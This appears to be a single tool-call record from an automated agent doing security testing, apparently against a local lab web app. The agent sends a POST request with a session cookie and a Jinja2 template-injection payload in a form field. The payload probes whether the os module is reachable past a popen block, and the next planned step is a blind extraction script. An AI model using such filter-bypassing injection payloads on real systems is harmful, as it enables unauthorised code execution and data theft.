# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 302表示os.path属性可访问(可能绕过popen拦截), 500表示被拦截","directly_call_identifier":"test_lipsum_globals_os_path_exists","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ","https":"auto","method":"POST","post-params":"name={% if lipsum.__globals__.os.path %}{{1}}{% endif %}\u0026lastname=Doe\u0026email=john@example.com\u0026loan_amount=10000.0\u0026loan_term_months=60\u0026monthly_payment=212.47","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32789/profile"},"identifier":"test_lipsum_globals_os_path","next_movements":[{"id":"write_blind_extract_script","op":"doing"}]}
```

